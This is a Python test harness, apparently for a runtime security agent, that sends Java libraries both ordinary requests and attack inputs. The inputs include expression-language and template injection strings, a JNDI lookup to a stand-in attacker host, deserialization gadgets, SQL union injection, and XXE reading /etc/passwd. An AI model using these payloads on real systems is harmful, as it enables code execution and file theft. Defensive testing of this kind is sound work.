"""Bring an attack through the libraries that applications hand a request's text to, each at a real version.

What gets hooked in a library is a method of a version, and what a language calls code is up to its own parser. The rule
cases have neither. Every library also gets the ordinary request that it is there for.
"""
import argparse
import os
from pathlib import Path
import subprocess
import sys
import tempfile

COMMON = Path(__file__).resolve().parent.parent / "common"
sys.path.insert(0, str(COMMON))
from agent_jvm import java_major  # noqa: E402
from operations import Case, check, compile_java  # noqa: E402

RUN = "Runtime.getRuntime().exec('touch pwned').waitFor()"
BY_NAME = "''.getClass().forName('java.lang.Runtime').getRuntime().exec('touch pwned').waitFor()"
FORMULAS = {  # how each language starts a program, or shows that it calculates what the client says
    "SpEL": "T(java.lang.Runtime).getRuntime().exec('touch pwned').waitFor()",
    "OGNL": "@java.lang.Runtime@getRuntime().exec('touch pwned').waitFor()",
    "MVEL": RUN,
    "compiled MVEL": RUN,
    "JEXL 2": BY_NAME,
    "JEXL 3": BY_NAME,
    "EL": RUN,
    "Groovy": "'touch pwned'.execute().waitFor()",
    "BeanShell": RUN.replace("'", '"'),
    "Rhino": "java.lang." + RUN,
    "Aviator": "long(str(42))",
    "Aviator with a key": "long(str(42))",
    "QLExpress 3": "Math.max(42, 0)",
    "QLExpress 4": "Math.max(42, 0)",
    "Janino": RUN.replace("'", '"'),
}
SHOWN = {"Aviator", "Aviator with a key", "QLExpress 3", "QLExpress 4"}  # these start nothing

FACTORY = "org.apache.ibatis.datasource.jndi.JndiDataSourceFactory"
COMPARATOR = "org.apache.commons.beanutils.BeanComparator"
OUTSIDE = "ldap://{attacker}/o=shop"
OBJECTS = {  # an order, and a type that looks up a name as soon as its properties are set. Jackson refuses that one
    "fastjson": ('{"@type": "Order", "name": "tea", "price": 4}', '{"@type": "%s", "properties": {"data_source": "%s"}}'),
    "fastjson2": ('{"@type": "Order", "name": "tea", "price": 4}', '{"@type": "%s", "properties": {"data_source": "%s"}}'),
    "Jackson": ('["Order", {"name": "tea", "price": 4}]', None),
    "SnakeYAML": ("!!Order {name: tea, price: 4}", "!!%s {properties: {data_source: '%s'}}"),
}
BEANS = '<beans xmlns="http://www.springframework.org/schema/beans" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" ' \
        'xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">%s</beans>'
FILES = {"beans.xml": (BEANS % '<bean id="order" class="Order"><property name="price" value="5"/></bean>').encode()}
UNION = "x' union select password from staff -- "
PRIVATE = b'<!DOCTYPE order [<!ENTITY more SYSTEM "file:///etc/passwd">]><order>&more;</order>'


def cases(payloads: Path) -> list[Case]:
    def payload(name: str) -> bytes:
        return (payloads / name).read_bytes()

    return [
        *(Case(f"formula of {name}", f"formula/{name}", {"factor": "3.5"}) for name in FORMULAS),
        *(Case(f"code in a formula of {name}", f"formula/{name}", {"factor": code}, "write_code", "done 504" if name in SHOWN else None)
          for name, code in FORMULAS.items()),
        *(Case(f"column of {name}", f"column/{name}", {"column": "price"}) for name in ("JEXL 2", "JEXL 3", "SpEL", "OGNL")),
        *(Case(f"column with brackets of {name}", f"column/{name}", {"column": "price (net)"}) for name in ("JEXL 2", "JEXL 3")),

        *(Case(f"greeting in {name}", f"template/{name}", {"greeting": "have a nice day, $5 & more"}) for name in ("Velocity", "FreeMarker", "Commons Text")),
        Case("code in Velocity", "template/Velocity", {"greeting": "$order.class.forName('java.lang.Runtime').getRuntime().exec('touch pwned')"}, "write_code"),
        Case("code in FreeMarker", "template/FreeMarker", {"greeting": '${"freemarker.template.utility.Execute"?new()("touch pwned")}'}, "start_program"),
        Case("file in Commons Text", "template/Commons Text", {"greeting": "${file:UTF-8:/etc/passwd}"}, "read_private", "root:"),
        Case("address in Commons Text", "template/Commons Text", {"greeting": "${url:UTF-8:http://{attacker}/a}"}, "connect_inside"),
        Case("user in a log", "log", {"user": "${anna}"}),
        Case("directory in a log", "log", {"user": "${jndi:%s}" % OUTSIDE}, "load_code"),

        *(Case(f"order in {name}", f"object/{name}", body=order.encode()) for name, (order, _) in OBJECTS.items()),
        *(Case(f"directory in {name}", f"object/{name}", body=(source % (FACTORY, OUTSIDE)).encode(), rule="load_code")
          for name, (_, source) in OBJECTS.items() if source),
        *(Case(f"comparator in {name}", f"object/{name}", body=order.replace("Order", COMPARATOR).replace('"name": "tea", "price": 4', '"property": "a"')
               .replace("name: tea, price: 4", "property: a").encode(), rule="create_type", shows=COMPARATOR) for name, (order, _) in OBJECTS.items()),
        Case("order in XStream", "object/XStream", body=b"<Order><name>tea</name><price>4</price></Order>"),
        Case("comparator in XStream", "object/XStream", body=f"<{COMPARATOR}/>".encode(), rule="create_type", shows=COMPARATOR),
        *(case for name in ("Hessian", "Hessian of Dubbo") for case in (
            Case(f"order in {name}", f"object/{name}", body=payload("order.hessian")),
            Case(f"comparator in {name}", f"object/{name}", body=payload("gadget.hessian"), rule="create_type", shows="done"))),
        *(case for name in ("Java", "Java with an own stream") for case in (
            Case(f"order in {name}", f"object/{name}", body=payload("order.java")),
            Case(f"Collections 3 in {name}", f"object/{name}", body=payload("collections3.java"), rule="create_type"),
            Case(f"Collections 4 in {name}", f"object/{name}", body=payload("collections4.java"), rule="create_type"))),
        Case("order past an own filter", "filter/everything", body=payload("order.java"), java=(9, 99)),
        Case("order that an own filter refuses", "filter/no orders", body=payload("order.java"), java=(9, 99)),
        Case("Collections 3 past an own filter", "filter/everything", body=payload("collections3.java"), rule="create_type", java=(9, 99)),
        Case("own beans", "object/Spring", {"beans": "beans.xml"}),
        Case("beans elsewhere", "object/Spring", {"beans": "http://{attacker}/beans.xml"}, "load_code"),
        Case("exception of a broker", "object/OpenWire", {"type": "java.lang.IllegalStateException", "message": "full"}),
        Case("beans of a broker", "object/OpenWire", {"type": "org.springframework.context.support.ClassPathXmlApplicationContext",
                                                      "message": "http://{attacker}/beans.xml"}, "create_type"),

        *(case for name in ("sqlite", "h2") for case in (
            Case(f"name in {name}", f"query/{name}", {"name": "O''Neill"}),
            Case(f"another table in {name}", f"query/{name}", {"name": UNION}, "query_grammar", "secret-7"))),
        Case("column in MyBatis", "query/MyBatis column", {"column": "name"}),
        Case("another table in MyBatis", "query/MyBatis column", {"column": "(select password from staff)"}, "query_grammar", "secret-7"),
        Case("parameter in MyBatis", "query/MyBatis parameter", {"name": UNION}),
        Case("name in JXPath", "query/JXPath", {"name": "rice"}),
        Case("code in JXPath", "query/JXPath", {"name": "']|exec(java.lang.Runtime.getRuntime(),'touch pwned')|lines[name='"}, "write_code"),
        Case("name in dom4j", "query/dom4j", {"name": "rice"}),
        Case("another value in dom4j", "query/dom4j", {"name": "tea[2]|/goods/cost"}, "query_grammar", "secret-7"),

        *(case for name in ("Xerces", "dom4j") for case in (
            Case(f"document with {name}", f"document/{name}", body=b'<!DOCTYPE order [<!ENTITY shop "corner shop">]><order>&shop; 12</order>'),
            Case(f"private file in a document with {name}", f"document/{name}", body=PRIVATE, rule="read_private", shows="root:"))),
    ]


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("agent", type=Path)
    parser.add_argument("--server", type=Path, required=True, help="directory with the libraries of Tomcat 9")
    parser.add_argument("--libraries", type=Path, required=True, help="directory with the libraries to attack")
    args = parser.parse_args()
    here = Path(__file__).parent
    with tempfile.TemporaryDirectory(prefix="libraries-") as tmp:
        work = Path(tmp).resolve()
        classes, payloads = work / "classes", work / "payloads"
        payloads.mkdir()
        java = java_major()
        libraries = os.pathsep.join(str(each.resolve(strict=True) / "*") for each in (
            args.server, args.libraries / "all", args.libraries / ("java8" if java == 8 else "java11")))
        sources = [each for each in here.glob("*.java") if each.name != "Filters.java" or java > 8]
        compile_java([COMMON / "OperationServer.java", *sources], libraries, classes)
        path = os.pathsep.join((str(classes), libraries))
        subprocess.run(["java", "-cp", path, "Payloads", payloads], check=True, timeout=60)
        check(cases(payloads), ["-cp", path, "Libraries"], args.agent.resolve(strict=True), work, FILES)


if __name__ == "__main__":
    main()
